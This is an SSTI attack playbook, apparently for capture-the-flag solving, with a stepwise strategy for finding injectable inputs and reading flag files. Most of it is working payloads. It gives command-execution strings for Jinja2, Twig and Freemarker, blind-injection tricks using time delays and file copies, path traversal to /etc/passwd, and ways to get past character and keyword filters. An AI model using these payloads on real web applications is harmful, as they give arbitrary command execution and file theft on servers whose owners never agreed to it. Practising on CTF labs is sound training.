# Attack Guide: SSTI (Server-Side Template Injection)
Tags: ssti, server-side template injection, template injection, jinja2, twig

## Strategy
1. Find any input reflected in the page (name=, q=, search=, template=).
2. FIRST try injecting {FLAG} as the input — Django/Flask often has flag in template context.
3. If {FLAG} fails, try {flag}, {secret}, {password}.
4. Test with a math expression like {{7*7}} to confirm template engine evaluates it.
5. Django: flag is almost always in context as FLAG. Try ?name={FLAG}.
6. Jinja2 (Python/Flask): if context vars don't work, escalate via config -> subclass traversal -> OS command.
7. Twig (PHP): different syntax, use Twig-specific escalation paths.
8. Freemarker (Java): use Freemarker Execute class.
9. Goal: read /flag.txt or use {FLAG} context variable — try context variable FIRST.

## Jinja2 Escalation (Python/Flask)
- {{config}} to read Flask config
- {{config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read()}}
- {{''.__class__.__mro__[1].__subclasses__()}} to list available classes
- {{request.application.__globals__.__builtins__.__import__('os').popen('cat /flag.txt').read()}}
- Flag locations: /flag.txt, /tmp/flag.txt, /app/flag.txt

## Twig Escalation (PHP)
Twig uses the same {{}} syntax but has PHP-specific objects:
- {{7*7}} to confirm (returns 49)
- {{_self.env.getFilter('system')}} — check if system() is available
- {{['cat /flag.txt']|filter('system')}} — execute OS command (Twig 3.x)
- {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('cat /flag.txt')}} — older Twig
- {{app.request.server.all|join('<br>')}} — dump server variables
- Try /flag.txt, /tmp/flag, /app/flag.txt, /var/www/html/flag.txt

## Freemarker Escalation (Java)
- ${'freemarker.template.utility.Execute'?new()('cat /flag.txt')}
- <#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag.txt")}

## Blind SSTI (No Direct Output)
When injection is confirmed ({{7*7}} causes different behavior) but output is not reflected:
1. **Out-of-band / file write**: {{config.__class__.__init__.__globals__['os'].popen('cp /flag.txt /app/static/flag.txt').read()}} then GET /static/flag.txt
2. **Error-based extraction**: Force an error that includes the flag in the error message: {{().__class__.__bases__[0].__subclasses__()[X]('/flag.txt').read()}} (find file reader subclass index)
3. **Redirect-based**: Inject into a field that ends up in a redirect Location header — the flag appears in the redirect URL.
4. **Time-based**: {{config.__class__.__init__.__globals__['os'].popen('sleep 5').read()}} confirms execution even without output.

## SSTI + Path Traversal Combo
When the template name or path is user-controlled:
- Try ../../flag.txt or ../../../etc/passwd as the template path parameter.
- Flask render_template('../../flag.txt') may read arbitrary files.
- If using `template=` param, try direct path traversal: template=../../../flag.txt

## SSTI Filter Bypass
When certain characters or keywords are blocked:
- `{{` blocked? Try `{%print(7*7)%}` or `{%if 7*7==49%}yes{%endif%}`
- `_` blocked? Try `{{request|attr('application')}}` or hex encoding
- `config` blocked? Try `{{request.application.__globals__}}`
- `.` blocked? Try `{{config['SECRET_KEY']}}` bracket notation
- `[` blocked? Try `{{config|attr('SECRET_KEY')}}`
